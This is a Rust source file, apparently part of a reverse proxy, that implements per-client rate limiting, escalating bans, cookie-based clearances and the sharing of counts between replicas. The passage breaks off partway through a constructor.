//! Rate limits, bans and what `protect` finds: rules of a site, counted
//! per client address.
//!
//! What is counted lives here and not in the config snapshot, so a reload
//! keeps the counts and bans of the rules it did not change. All workers
//! share it, since a client's connections are spread over them.
//!
//! A client that is refused learns nothing about the rule that refused it;
//! the log, the metrics and the `security` command say who was refused and why.
//!
//! With several replicas of the proxy, each counts what it sees itself and
//! adds to that what the others say they have counted: see `Heard`. No
//! request waits for another replica to find out.

use std::collections::{BTreeMap, HashMap};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::sync::atomic::Ordering::{Relaxed, SeqCst};
use std::sync::atomic::{AtomicBool, AtomicU32, AtomicU64};
use std::sync::{Arc, LazyLock, Mutex, MutexGuard, OnceLock, Weak};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use http::request::Parts;

use crate::challenge;
use crate::client::Net;
use crate::config::{self, Matcher, ProtectMode, When};
use crate::path::{Loose, Reading};
use crate::protect::{self, Action, Finding};
use crate::shut::Shut;

const SHARDS: usize = 16;
/// Clients remembered per rule and shard: an attack from very many
/// addresses must not be able to fill the memory. Beyond this, those for
/// whom the least was counted make way for new ones: see `make_room`.
const MAX_CLIENTS: usize = 8192;
/// How many clients a full shard lets go of at a time, at the least, so
/// that it seldom has to.
const MAKE_ROOM: usize = MAX_CLIENTS / 8;
/// For how long a shard that had next to nobody to let go of is not looked
/// through again, in milliseconds.
const NO_ROOM: u64 = 1000;

/// The time in milliseconds. It starts out as the clock on the wall has it,
/// so that the windows of all replicas begin and end together, and goes on
/// steadily from there whatever is done to that clock.
fn now() -> u64 {
    static START: LazyLock<(u64, Instant)> = LazyLock::new(|| {
        let since_1970 = SystemTime::now().duration_since(UNIX_EPOCH);
        (
            since_1970.map_or(0, |d| d.as_millis() as u64),
            Instant::now(),
        )
    });
    START.0 + START.1.elapsed().as_millis() as u64
}

/// The time in seconds since 1970, as `now` has it.
pub fn seconds_now() -> u64 {
    now() / 1000
}

/// The address a client is counted under: the address it is
/// (`client::canonical`), and an IPv6 user has a whole /64 to pick
/// addresses from, so that is counted as one.
pub fn subject(client: IpAddr) -> IpAddr {
    as_kept(crate::client::canonical(client))
}

/// An address that is what a client is counted under already, as a replica
/// tells of it or a listing shows it, as it is kept. It is not read again
/// as a client's: a /64 of IPv6 that has a translator's prefix (`nat64`)
/// would be an IPv4 address then, which is another client.
fn as_kept(subject: IpAddr) -> IpAddr {
    match subject.to_canonical() {
        IpAddr::V4(v4) => IpAddr::V4(v4),
        IpAddr::V6(v6) => IpAddr::V6(Ipv6Addr::from(u128::from(v6) & (u128::MAX << 64))),
    }
}

/// Events in a window of time and in the one before it, which together
/// estimate how many there were in the last window's length.
#[derive(Clone, Copy, Default)]
struct Window {
    index: u64,
    current: u32,
    previous: u32,
    /// What the other replicas counted in the same two windows, as far as
    /// they have said.
    elsewhere: [u32; 2],
    /// Whether the other replicas are still to be told what was counted
    /// here, and how much of `current` they have been told.
    untold: bool,
    told: u32,
}

impl Window {
    /// Brings it to window `index`, if that is later. A request reads the
    /// time before it waits for its client's lock, so it may come with the
    /// window before the one that another has brought this to a moment
    /// later: that one stays, and nothing counted is forgotten.
    fn roll(&mut self, index: u64) {
        if index > self.index {
            let next = index == self.index + 1;
            self.previous = if next { self.current } else { 0 };
            self.elsewhere = [0, if next { self.elsewhere[0] } else { 0 }];
            (self.current, self.told) = (0, 0);
            self.index = index;
        }
    }

    /// As `roll`, and how far into the window it is at that moment: one
    /// that came with the window before is at the beginning of this one,
    /// which it is within moments of.
    fn roll_at(&mut self, index: u64, elapsed: f64) -> f64 {
        self.roll(index);
        if self.index > index { 0.0 } else { elapsed }
    }

    /// Adds what other replicas counted as of window `index`: `now` of it
    /// in that window, `before` in the one before it. Where this has gone
    /// on to the next already, `now` is of the one before it here.
    fn heard_at(&mut self, index: u64, now: u32, before: u32) {
        self.roll(index);
        match self.index - index {
            0 => self.add_elsewhere(now, before),
            1 => self.add_elsewhere(0, now),
            _ => {}
        }
    }

    /// Whether the other replicas should hear at once of what was counted
    /// here, and not a moment later with the rest: when `limit` would be
    /// reached if each of the `replicas` had counted as much as this one
    /// has since the others were last told. Far from a limit that takes a
    /// burst; close to it, every request does.
    fn pressing(&self, elapsed: f64, limit: u32, replicas: i64) -> bool {
        let untold = f64::from(self.current.saturating_sub(self.told));
        replicas > 1 && untold * replicas as f64 >= f64::from(limit) - self.recent(elapsed)
    }

    /// Everything in this window, and the share of the previous one that
    /// is still within a window's length of now: what was counted here,
    /// and what the other replicas counted.
    fn recent(&self, elapsed: f64) -> f64 {
        let [now, before] = self.elsewhere.map(f64::from);
        (self.previous as f64 + before) * (1.0 - elapsed) + self.current as f64 + now
    }

    fn forgettable(&self, index: u64) -> bool {
        self.index + 1 < index
    }

    /// Whether nothing in it was counted here: it holds only what other
    /// replicas said.
    fn only_heard(&self) -> bool {
        self.current == 0 && self.previous == 0
    }

    /// What was counted here as of window `index`: that window, what was
    /// counted in it, and what in the one before it. Should this be at a
    /// later window already, which a request can bring it to at any moment,
    /// then as of that one.
    fn here(&self, index: u64) -> (u64, u32, u32) {
        match index.checked_sub(self.index) {
            None | Some(0) => (self.index, self.current, self.previous),
            Some(1) => (index, 0, self.current),
            _ => (index, 0, 0),
        }
    }

    /// Adds what other replicas counted: `now` of it in this window, and
    /// `before` in the one before it.
    fn add_elsewhere(&mut self, now: u32, before: u32) {
        self.elsewhere[0] = self.elsewhere[0].saturating_add(now);
        self.elsewhere[1] = self.elsewhere[1].saturating_add(before);
    }
}

/// The window that `at` falls in, and how far into it that is (0 to 1).
fn position(at: u64, length: u64) -> (u64, f64) {
    (at / length, (at % length) as f64 / length as f64)
}

/// Something remembered per client, split up so that workers seldom wait
/// for each other.
struct Table<V> {
    shards: [Mutex<Shard<V>>; SHARDS],
    /// Whether any of them has clients that the other replicas are still to
    /// be told about.
    untold: AtomicBool,
}

struct Shard<V> {
    clients: HashMap<IpAddr, V>,
    /// The clients whose counts changed here since the other replicas were
    /// last told.
    untold: Vec<IpAddr>,
    /// Until when no room is looked for here, there having been none: for
    /// a client that is seen here, and for one that another replica tells
    /// of.
    no_room: [u64; 2],
}

impl<V: Default> Table<V> {
    fn new() -> Self {
        Table {
            shards: std::array::from_fn(|_| {
                Mutex::new(Shard {
                    clients: HashMap::new(),
                    untold: Vec::new(),
                    no_room: [0, 0],
                })
            }),
            untold: AtomicBool::new(false),
        }
    }

    fn shard(&self, client: IpAddr) -> MutexGuard<'_, Shard<V>> {
        (self.shards[Self::part(client)].lock()).unwrap_or_else(|e| e.into_inner())
    }

    /// Which of the parts a client is kept in.
    fn part(client: IpAddr) -> usize {
        let bits = match client {
            IpAddr::V4(v4) => u64::from(u32::from(v4)),
            IpAddr::V6(v6) => (u128::from(v6) >> 64) as u64,
        };
        (bits.wrapping_mul(0x9E37_79B9_7F4A_7C15) >> 60) as usize
    }

    /// Notes that what was counted here for a client changed, for the other
    /// replicas to be told: once, however often it changes before they are.
    /// `window` and `untold` are the client's and its shard's. If it is
    /// `pressing`, they are told at once.
    fn changed(
        &self,
        window: &mut Window,
        client: IpAddr,
        untold: &mut Vec<IpAddr>,
        pressing: bool,
    ) {
        if !shared() {
            return;
        }
        // Should nobody come for them, the list stops growing.
        if !window.untold && untold.len() < MAX_CLIENTS {
            window.untold = true;
            untold.push(client);
            // Whoever tells the others takes these two marks down and then
            // looks: first that something waits at all, then in which
            // tables. Put up in the other order here, and in the strictest
            // order that there is, a mark is either seen by the look that
            // is under way or asks for the next one.
            if !self.untold.load(SeqCst) {
                self.untold.store(true, SeqCst);
            }
            // One call wakes whoever tells the others, and it is made by
            // the first to have something for them.
            if !WAITING.load(SeqCst) && !WAITING.swap(true, SeqCst) {
                COUNTED.notify_one();
            }
        }
        if pressing && !PRESSING.load(SeqCst) && !PRESSING.swap(true, SeqCst) {
            HURRY.notify_one();
        }
    }
}

/// What is kept for a client, as a full table weighs it.
trait Weighed {
    /// How much was counted for the client that still matters, when room
    /// is needed for a client that is seen here, or with `heard` for one
    /// that another replica tells of. Nothing, if it is too old to matter.
    /// `None` if it has to stay whatever was counted.
    fn worth(&self, client: IpAddr, at: u64, index: u64, heard: bool) -> Option<u32>;
}

impl Weighed for Window {
    fn worth(&self, _client: IpAddr, _at: u64, index: u64, heard: bool) -> Option<u32> {
        if self.forgettable(index) {
            return Some(0);
        }
        let [now, before] = self.elsewhere;
        let elsewhere = now.saturating_add(before);
        match (self.only_heard(), heard) {
            // A client that is seen here comes before one only heard of...
            (true, false) => Some(0),
            // ...of which one makes way for another by what was counted,
            (true, true) => Some(elsewhere),
            // and for whom nothing goes that was counted here: what
            // another replica says never takes away what this one saw.
            (false, true) => None,
            (false, false) => {
                let here = self.current.saturating_add(self.previous);
                Some(here.saturating_add(elsewhere))
            }
        }
    }
}

impl Weighed for Offender {
    fn worth(&self, client: IpAddr, at: u64, index: u64, heard: bool) -> Option<u32> {
        // A ban always stays, but for that of a cookie, which goes last of
        // all that can: a banned address has eight cookies to be banned on
        // each replica, and they would fill the table sooner than the
        // addresses do. Where it was used, the cookie stays out with its
        // address: see `Security::cleared`.
        if self.until > at {
            return challenge::counted_for_a_cookie(client).then_some(u32::MAX);
        }
        let failures = self.failures.worth(client, at, index, heard)?;
        // One that has ended, and that the next would be longer for, goes
        // after every count of failures: the oftener the client was
        // banned, the later.
        match self.again > at {
            true => Some(failures.max(REMEMBERED << self.earlier.min(15))),
            false => Some(failures),
        }
    }
}

/// What a ban that has ended weighs in a full table while it is remembered,
/// at the least: more than any number of failures that a client has
/// without being banned.
const REMEMBERED: u32 = 1 << 16;

/// Makes room in a full shard. What no longer matters goes, all of it, and
/// then the clients for whom the least was counted, until an eighth of the
/// shard is free.
///
/// HAProxy flushes a few of the oldest entries of a table that is full,
/// and NGINX removes the state that was used least lately. Here the count
/// decides, age being seen to by the windows: whoever is close to a limit
/// is the last to be forgotten, and a flood of addresses that each ask
/// once pushes out nothing but itself. Taking many at a time keeps this
/// rare: a look through the shard for every request from a new address is
/// what such a flood would be after.
fn make_room<V: Weighed>(map: &mut HashMap<IpAddr, V>, at: u64, index: u64, heard: bool) {
    // How many clients there are for each size of count: none, one, up to
    // three, up to seven, and so on.
    let size = |worth: u32| (u32::BITS - worth.leading_zeros()) as usize;
    let mut clients = [0usize; u32::BITS as usize + 1];
    for (client, kept) in map.iter() {
        if let Some(worth) = kept.worth(*client, at, index, heard) {
            clients[size(worth)] += 1;
        }
    }
    // Every size below `last` goes, and of that one as many as it takes.
    let wanted = MAKE_ROOM.max(clients[0]);
    let (mut last, mut going) = (0, 0);
    while last < clients.len() - 1 && going + clients[last] < wanted {
        going += clients[last];
        last += 1;
    }
    let mut of_last = wanted - going;
    map.retain(
        |client, kept| match kept.worth(*client, at, index, heard).map(size) {
            None => true,
            Some(size) if size < last => false,
            Some(size) if size == last && of_last > 0 => {
                of_last -= 1;
                false
            }
            Some(_) => true,
        },
    );
}

/// The client's entry, made if there is room for it or room can be made:
/// for a client that is seen here, or with `heard` for one that another
/// replica tells of. `no_room` is the shard's.
fn entry<'a, V: Default + Weighed>(
    map: &'a mut HashMap<IpAddr, V>,
    no_room: &mut [u64; 2],
    client: IpAddr,
    at: u64,
    index: u64,
    heard: bool,
) -> Option<&'a mut V> {
    if map.len() >= MAX_CLIENTS && !map.contains_key(&client) {
        let no_room = &mut no_room[usize::from(heard)];
        if at < *no_room {
            return None;
        }
        make_room(map, at, index, heard);
        // Where next to nobody could go, which takes a shard of bans, or
        // for what is only heard of a shard of clients seen here, nobody
        // is asked again for a moment. Whoever comes then and finds no
        // room is not counted.
        if map.len() + MAKE_ROOM / 8 > MAX_CLIENTS {
            *no_room = at + NO_ROOM;
        }
        if map.len() >= MAX_CLIENTS {
            return None;
        }
    }
    Some(map.entry(client).or_default())
}

/// Whether what is counted here is told to other replicas.
static SHARED: AtomicBool = AtomicBool::new(false);
/// Whether something is waiting to be told, and what wakes whoever tells it.
static WAITING: AtomicBool = AtomicBool::new(false);
static COUNTED: tokio::sync::Notify = tokio::sync::Notify::const_new();
/// Whether some of it is close to a limit, and what cuts short the wait for
/// more to tell along with it.
static PRESSING: AtomicBool = AtomicBool::new(false);
static HURRY: tokio::sync::Notify = tokio::sync::Notify::const_new();

/// How many replicas count together, this one included, as far as this one
/// can tell: itself, and those it tells. None if counts are not shared.
fn replicas() -> i64 {
    match shared() {
        true => crate::metrics::REPLICAS_REACHED.load(Relaxed) + 1,
        false => 0,
    }
}

#[cfg(test)]
thread_local! {
    /// For a test to have what it counts noted, without the replicas of
    /// other tests telling each other about it.
    static SHARED_HERE: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

fn shared() -> bool {
    #[cfg(test)]
    if SHARED_HERE.get() {
        return true;
    }
    SHARED.load(Relaxed)
}

/// Requests let through per client, for one `rate_limit`.
struct Counter {
    /// In milliseconds.
    window: u64,
    clients: Table<Window>,
}

impl Counter {
    /// How many of the client's requests were let through in the last
    /// window's length, by all replicas as far as this one knows.
    fn recent(&self, client: IpAddr, at: u64) -> f64 {
        let (index, elapsed) = position(at, self.window);
        match self.clients.shard(client).clients.get_mut(&client) {
            Some(window) => {
                let elapsed = window.roll_at(index, elapsed);
                window.recent(elapsed)
            }
            None => 0.0,
        }
    }

    /// Counts a request, unless that would take the client over `limit`.
    /// Requests that are refused are not counted, so a client that keeps
    /// asking still gets `limit` of them answered in every window.
    fn admit(&self, client: IpAddr, at: u64, limit: u32) -> bool {
        let (index, elapsed) = position(at, self.window);
        let mut shard = self.clients.shard(client);
        let Shard {
            clients,
            untold,
            no_room,
        } = &mut *shard;
        let Some(window) = entry(clients, no_room, client, at, index, false) else {
            return true;
        };
        let elapsed = window.roll_at(index, elapsed);
        if window.recent(elapsed) >= limit as f64 {
            return false;
        }
        window.current += 1;
        let pressing = window.pressing(elapsed, limit, replicas());
        self.clients.changed(window, client, untold, pressing);
        true
    }

    /// Adds what other replicas let through for a client: `now` of it in
    /// the present window, `before` in the one before it. Returns whether
    /// there was room for that.
    fn heard(&self, client: IpAddr, now: u32, before: u32, at: u64) -> bool {
        if now == 0 && before == 0 {
            return true;
        }
        let (index, _) = position(at, self.window);
        let mut shard = self.clients.shard(client);
        let Shard {
            clients, no_room, ..
        } = &mut *shard;
        let Some(window) = entry(clients, no_room, client, at, index, true) else {
            return false;
        };
        window.heard_at(index, now, before);
        true
    }
}

#[derive(Default)]
struct Offender {
    failures: Window,
    /// Banned until then, in milliseconds as `now` counts them.
    until: u64,
    /// With a rule that says `doubling`: a ban that begins before then is
    /// one more in a row, and `earlier` is how many came before the last
    /// in that row. Nothing is in a row while this is 0.
    again: u64,
    earlier: u8,
    /// The last paths the client probed, here or at another replica, so
    /// that asking for the same missing thing again is not held against it
    /// again.
    probed: [u32; PROBES],
    next: u8,
    /// Which count of failures this is, of all that started over here: see
    /// `ERA`. None yet while it is 0.
    era: u32,
}

/// Probed paths remembered per client.
pub const PROBES: usize = 8;

/// Counts of failures that started over on this replica, all told. A ban
/// that begins, or one that is lifted, makes a client's failures start
/// over, and the count gets the next number: it is how the other replicas
/// tell a count that started over from one they heard of before.
static ERA: AtomicU32 = AtomicU32::new(1);

impl Offender {
    /// Forgets the failures so far, those counted here and those counted
    /// elsewhere: a ban begins.
    fn start_over(&mut self) {
        let failures = &mut self.failures;
        (failures.current, failures.previous, failures.told) = (0, 0, 0);
        failures.elsewhere = [0, 0];
        self.era = ERA.fetch_add(1, Relaxed) + 1;
    }

    /// Remembers a path that the client probed, unless it is remembered
    /// already. Returns whether it was not.
    fn probe(&mut self, print: u32) -> bool {
        if self.probed.contains(&print) {
            return false;
        }
        self.probed[self.next as usize % PROBES] = print;
        self.next = self.next.wrapping_add(1);
        true
    }
}

/// Refused requests and bans per client, for one `ban`.
struct Bans {
    clients: Table<Offender>,
    /// The span that failures are counted in, in milliseconds.
    window: u64,
    /// What another replica's word about a ban is held to: how long the
    /// rule bans for, in milliseconds, first and at the most, and whom the
    /// site's rules leave alone.
    duration: AtomicU64,
    longest: AtomicU64,
    exempt: Mutex<Vec<Net>>,
    /// Whether the rule only counts whom it would ban, and refuses nobody.
    counting: std::sync::atomic::AtomicBool,
    /// The cookies let in here: see `Security::cleared`.
    cleared: Mutex<Clearances>,
}

/// The cookies let in per banned address, and the address each is for.
#[derive(Default)]
struct Clearances {
    of: HashMap<IpAddr, Cleared>,
    owner: HashMap<IpAddr, IpAddr>,
    /// How many addresses there were when those of ended bans were last
    /// let go of, and when that was.
    tidied: usize,
    tidied_at: u64,
}

/// The cookies let in for a banned address, for the ban that ends at
/// `until`, each with whether it was banned since.
#[derive(Default)]
struct Cleared {
    until: u64,
    cookies: Vec<(IpAddr, bool)>,
    /// Another replica, or the proxy before this one, let a cookie in for
    /// the address: what the door is kept open by here (`keeps_out`),
    /// before the cookie has been shown here.
    elsewhere: bool,
}

impl Cleared {
    /// Whether somebody behind the address is let in while the ban lasts.
    fn lets_in(&self, at: u64) -> bool {
        self.until > at && (self.elsewhere || self.cookies.iter().any(|(_, banned)| !banned))
    }
}

impl Clearances {
    /// Lets go of those of ended bans now and then, as many more come,
    /// and with them what their cookies were for.
    fn tidy(&mut self, at: u64) {
        if self.of.len() < 2 * self.tidied + 64 {
            return;
        }
        self.tidy_now(at);
    }

    fn tidy_now(&mut self, at: u64) {
        self.tidied_at = at;
        let Clearances {
            of, owner, tidied, ..
        } = self;
        of.retain(|_, cleared| {
            let ended = cleared.until <= at;
            if ended {
                for (cookie, _) in &cleared.cookies {
                    owner.remove(cookie);
                }
            }
            !ended
        });
        *tidied = of.len();
    }

    /// The ban of an address was lifted: what another replica said of who
    /// is let in from it was for that ban, and is not kept for the next.
    fn lifted(&mut self, client: IpAddr) {
        let Some(cleared) = self.of.get_mut(&client) else {
            return;
        };
        cleared.elsewhere = false;
        if cleared.cookies.is_empty() {
            self.of.remove(&client);
        }
    }

    /// Notes that a ban of a cookie began, here or at another replica, or
    /// with `false` that it was lifted. A banned cookie stays out, also once
    /// a full table has let go of its ban.
    fn banned(&mut self, cookie: IpAddr, banned: bool) {
        let Some(subject) = self.owner.get(&cookie) else {
            return;
        };
        let cleared = self.of.get_mut(subject).map(|c| c.cookies.iter_mut());
        if let Some((_, flag)) = cleared.and_then(|mut c| c.find(|(k, _)| *k == cookie)) {
            *flag = banned;
        }
    }
}

impl Bans {
    fn clearances(&self) -> MutexGuard<'_, Clearances> {
        self.cleared.lock().unwrap_or_else(|e| e.into_inner())
    }

    /// Whether the rule keeps every connection of an address out now: the
    /// address is banned, the rule refuses, and nobody behind the address
    /// showed that it is not the one that was banned. One that did comes
    /// in with its cookie, which is said after the handshake: unless
    /// `whoever` says that the door is shut to those too (`shut::Shut`).
    fn keeps_out(&self, client: IpAddr, at: u64, whoever: bool) -> bool {
        if self.counting.load(Relaxed) {
            return false;
        }
        let until = (self.clients.shard(client).clients.get(&client)).map(|o| o.until);
        if until.is_none_or(|until| until <= at) {
            return false;
        }
        // Whom the site's rules leave alone now is not kept out by a ban
        // from before they did.
        let exempt = self.exempt.lock().unwrap_or_else(|e| e.into_inner());
        if exempt.iter().any(|net| net.contains(client)) {
            return false;
        }
        drop(exempt);
        if whoever {
            return true;
        }
        let cleared = self.clearances();
        !(cleared.of.get(&client)).is_some_and(|cleared| cleared.lets_in(at))
    }
}

/// How long a ban is that follows `earlier` others in a row, under a rule
/// that bans for `first` and at the most for `longest`: twice as long each
/// time. Without `doubling` the two are the same, and so is every ban.
///
/// sshguard doubles every block as well, and fail2ban can; both without an
/// end unless one is set. OpenSSH adds its penalties up to a maximum, and a
/// BGP router holds an unstable route down for no longer than a set time,
/// "regardless of the prior history". Here the rule always names the end.
fn length(first: u64, longest: u64, earlier: u8) -> u64 {
    let times = 1u64.checked_shl(u32::from(earlier)).unwrap_or(u64::MAX);
    first.saturating_mul(times).min(longest)
}

/// Until when a ban that ends at `until` is remembered, for the next to be
/// one more in a row: as long again as the longest ban is. 0 if the rule
/// does not make bans longer.
///
/// fail2ban forgets a ban after a day and sshguard an attacker half an
/// hour after its last attack, whatever the bans are set to. A client that
/// stays out of trouble for as long as the worst ban would have kept it
/// out starts over.
fn again(until: u64, first: u64, longest: u64) -> u64 {
    match longest > first {
        true => until.saturating_add(longest),
        false => 0,
    }
}

impl Bans {
    /// Adds the failures that other replicas counted for a client: `now` of
    /// them in the present window, `before` in the one before it. `probed`
    /// has the paths it asked them for. Returns whether there was room for
    /// that.
    fn heard(
        &self,
        client: IpAddr,
        now: u32,
        before: u32,
        probed: &[u32; PROBES],
        at: u64,
    ) -> bool {
        if now == 0 && before == 0 && probed.iter().all(|print| *print == 0) {
            return true;
        }
        let (index, _) = position(at, self.window);
        let mut shard = self.clients.shard(client);
        let Shard {
            clients, no_room, ..
        } = &mut *shard;
        let Some(offender) = entry(clients, no_room, client, at, index, true) else {
            return false;
        };
        // A print of a header's value is this replica's: see `protect`.
        let paths = probed
            .iter()
            .filter(|print| **print != 0 && !protect::of_a_header(**print));
        for print in paths {
            offender.probe(*print);
        }
        // While it is banned nothing counts, as with failures seen here:
        // what comes in now was counted before the others heard of the ban.
        if offender.until <= at {
            offender.failures.heard_at(index, now, before);
        }
        true
    }
}

/// How often the rules of a site applied: refused, then only counted.
#[derive(Default)]
struct Events {
    limited: [AtomicU64; 2],
    banned: [AtomicU64; 2],
    /// Per finding, by what it led to: see `OUTCOMES`.
    found: [[AtomicU64; 4]; Finding::ALL.len()],
}

/// What a finding can lead to, as the metrics call it. The last is for
/// count mode.
const OUTCOMES: [&str; 4] = ["refused", "struck", "noted", "counted"];

/// State by site name and rule as written. A rule that leaves the config
/// takes its state with it.
#[derive(Default)]
struct Registry {
    counters: HashMap<(String, String), Weak<Counter>>,
    bans: BTreeMap<(String, String), Weak<Bans>>,
    events: BTreeMap<String, Arc<Events>>,
}

static REGISTRY: LazyLock<Mutex<Registry>> = LazyLock::new(Mutex::default);

/// The state of every rule there is now, held for as long as this lives,
/// whatever becomes of the config that has it: for a proxy that may take
/// the work back after its config is gone.
pub struct Held {
    _bans: Vec<Arc<Bans>>,
    _counters: Vec<Arc<Counter>>,
}

pub fn held() -> Held {
    let registry = registry();
    Held {
        _bans: registry.bans.values().filter_map(Weak::upgrade).collect(),
        _counters: registry
            .counters
            .values()
            .filter_map(Weak::upgrade)
            .collect(),
    }
}

fn registry() -> MutexGuard<'static, Registry> {
    REGISTRY.lock().unwrap_or_else(|e| e.into_inner())
}

struct Limit {
    matcher: Matcher,
    when: When,
    limit: u32,
    count: bool,
    /// For the time of an attack alone.
    attack: bool,
    /// For how long a request that it refuses is held first.
    delay: Option<Duration>,
    text: String,
    counter: Arc<Counter>,
    /// What requests are counted together by: the client, if nothing.
    per: Vec<config::Per>,
}

impl Limit {
    /// What a request of `client` is counted under by this rule: an
    /// address, as the counters and what replicas tell each other are
    /// kept by one. The client's own, its subnet's, or one that is made up
    /// for what the rule counts by beyond that: the fingerprint, the
    /// autonomous system, the country.
    ///
    /// A request that lacks one of those, as one over plain HTTP has no
    /// fingerprint and an address may be in no database, is counted by its
    /// subnet if the rule says so, and by its client otherwise: never
    /// together with all the others that lack it, nor by the rest of what
    /// the rule names, which may be far more than the rule was written
    /// for.
    ///
    /// And whether that is something more than one client is counted
    /// under: a part of the net, or a kind of program, a network or a
    /// country that is not counted at the client's own address.
    fn key(&self, client: IpAddr, whole: IpAddr, print: Option<u64>) -> (IpAddr, bool) {
        use config::Per;
        let has = |part: Per| self.per.contains(&part);
        let at = match (has(Per::Subnet), has(Per::Client)) {
            (true, _) => Some(subnet(client)),
            (false, true) => Some(client),
            (false, false) => None,
        };
        let narrow = (at.unwrap_or(client), has(Per::Subnet));
        let mut wide = Wide::default();
        if has(Per::Fingerprint) {
            let Some(print) = print else {
                return narrow;
            };
            wide.print = Some(print);
        }
        if has(Per::Asn) || has(Per::Country) {
            // By the address as it is, not by the part of the net that
            // an address of IPv6 is counted under: a database may tell
            // networks apart that are smaller than that.
            let found = crate::geo::find(whole);
            if has(Per::Asn) {
                let Some(asn) = found.asn else {
                    return narrow;
                };
                wide.asn = Some(asn);
            }
            if has(Per::Country) {
                let Some(country) = found.country else {
                    return narrow;
                };
                wide.country = Some(country);
            }
        }
        match wide == Wide::default() {
            true => narrow,
            false => (made_up(at, wide), !has(Per::Client)),
        }
    }
}

/// What a limit counts by beyond an address.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct Wide {
    print: Option<u64>,
    asn: Option<u32>,
    country: Option<[u8; 2]>,
}

/// An address that stands for what a limit counts by beyond an address,
/// by itself or at an address: in a part of IPv6 that no client's address
/// is in (`ff01::/16`, beside that of the cookies), and all of it in the
/// first half, which is what is kept of an address of IPv6.
fn made_up(at: Option<IpAddr>, wide: Wide) -> IpAddr {
    let mut said = b"porten counted by 2\n".to_vec();
    match at {
        None => said.push(0),
        Some(IpAddr::V4(v4)) => {
            said.push(4);
            said.extend_from_slice(&v4.octets());
        }
        Some(IpAddr::V6(v6)) => {
            said.push(6);
            said.extend_from_slice(&v6.octets());
        }
    }
    // Each with a mark of its own, so that no two say the same bytes.
    if let Some(print) = wide.print {
        said.push(b'p');
        said.extend_from_slice(&print.to_be_bytes());
    }
    if let Some(asn) = wide.asn {
        said.push(b'a');
        said.extend_from_slice(&asn.to_be_bytes());
    }
    if let Some(country) = wide.country {
        said.push(b'c');
        said.extend_from_slice(&country);
    }
    let hash = ring::digest::digest(&ring::digest::SHA256, &said);
    let mut octets = [0u8; 16];
    octets[..2].copy_from_slice(&[0xff, 0x01]);
    octets[2..8].copy_from_slice(&hash.as_ref()[..6]);
    IpAddr::V6(Ipv6Addr::from(octets))
}

/// The part of the net an address is in: its /24 if it is of IPv4, its /48
/// if it is of IPv6, which is what a site or a customer is commonly given
/// of each.
pub(crate) fn subnet(client: IpAddr) -> IpAddr {
    match client {
        IpAddr::V4(v4) => IpAddr::V4(Ipv4Addr::from(u32::from(v4) & (u32::MAX << 8))),
        IpAddr::V6(v6) => IpAddr::V6(Ipv6Addr::from(u128::from(v6) & (u128::MAX << 80))),
    }
}

struct BanRule {
    failures: u32,
    /// In milliseconds, like `duration` and `longest`.
    window: u64,
    duration: u64,
    longest: u64,
    statuses: Vec<u16>,
    count: bool,
    challenge: bool,
    text: String,
    bans: Arc<Bans>,
}

/// A `protect` line of the site.
struct Guard {
    matcher: Matcher,
    when: When,
    mode: Option<ProtectMode>,
    findings: Vec<(Finding, Action)>,
    body: Option<bool>,
    headers: Option<bool>,
}

/// What `protect` does for one request, after every line that covers it
/// had its say.
#[derive(Clone, Copy)]
pub struct Policy {
    actions: [Action; Finding::ALL.len()],
    count: bool,
    /// What would strike refuses instead.
    strict: bool,
    /// Forms and JSON in request bodies are read too.
    body: bool,
    /// Cookies, `User-Agent` and `Referer` are looked at.
    headers: bool,
    /// A line says what a body that cannot be read leads to.
    unread_said: bool,
}

/// Two are the same where they do the same: a line that says of a body
/// that cannot be read what is done with one anyway makes no other policy.
impl PartialEq for Policy {
    fn eq(&self, other: &Policy) -> bool {
        let leads_to = |policy: &Policy| Finding::ALL.map(|finding| policy.leads_to(finding));
        let said = |p: &Policy| (p.count, p.strict, p.body, p.headers);
        said(self) == said(other) && leads_to(self) == leads_to(other)
    }
}

impl Policy {
    /// What a finding leads to for the request.
    fn leads_to(self, finding: Finding) -> Action {
        match self.actions[finding as usize] {
            // In strict mode a strike is as much as a refusal, bar one
            // that is known only from the answer.
            Action::Strike if self.strict && !finding.known_from_answer() => Action::Refuse,
            // Nor is a body passed on unread there, which padding it
            // would otherwise see to, unless the site says what else is
            // done with one.
            Action::Log if self.strict && finding == Finding::LargeBody && !self.unread_said => {
                Action::Refuse
            }
            action => action,
        }
    }
}

/// A rule that applied to a request.
pub struct Hit<'a> {
    /// Whether the request is refused, or only noted (`count`).
    pub refused: bool,
    /// Whether the request counts towards a ban whatever its answer is.
    pub strike: bool,
    /// For the log: `limited`, `banned`, or `would_limit`, `would_ban`;
    /// for a finding `refused`, `struck`, `noted`, or `would_refuse`,
    /// `would_strike`.
    pub what: &'static str,
    /// The rule as written in the config, or the name of the finding.
    pub rule: &'a str,
    /// The query parameter or body field the finding was in, if it was in
    /// one.
    pub param: Option<&'a str>,
    /// Whether the finding was made in the body of the request.
    pub body: bool,
    /// Whether a limit refused that counted this request together with
    /// those of other clients: a part of the net, a kind of program. Such
    /// a refusal is not the one client's doing, and is not held against it
    /// (`ban ... { status 429 }`): the others it shares the limit with may
    /// have used it up, a flood that looks like its browser among them.
    pub shared: bool,
    /// For how long the request is to be held before it is refused, where
    /// the limit that refuses it says so (`delay`).
    pub delay: Option<Duration>,
}

/// The rate limits and the ban of one site.
pub struct Security {
    site: String,
    exempt: Vec<Net>,
    limits: Vec<Limit>,
    ban: Option<BanRule>,
    guards: Vec<Guard>,
    events: Arc<Events>,
}

impl Security {
    pub fn new(name: &str, site: &config::Site) -> Security {
        let mut registry = registry();
        registry.counters.retain(|_, c| c.strong_count() > 0);
        registry.bans.retain(|_, b| b.strong_count() > 0);

        let limits: Vec<_> = site
            .rate_limits
            .iter()
            .map(|rule| {
                let key = (name.to_string(), rule.text.clone());
                let counter = registry
                    .counters
                    .get(&key)
                    .and_then(Weak::upgrade)
                    .unwrap_or_else(|| {
                        Arc::new(Counter {
                            window: rule.window * 1000,
                            clients: Table::new(),
                        })
                    });
                registry.counters.insert(key, Arc::downgrade(&counter));
                Limit {
                    matcher: rule.matcher.clone(),
                    when: rule.when.clone(),
                    limit: rule.limit,
                    count: rule.count,
                    attack: rule.attack,
                    delay: rule.delay,
                    text: rule.text.clone(),
                    counter,
                    per: rule.per.clone(),
                }
            })
            .collect();
        let ban = site.ban.as_ref().map(|rule| {
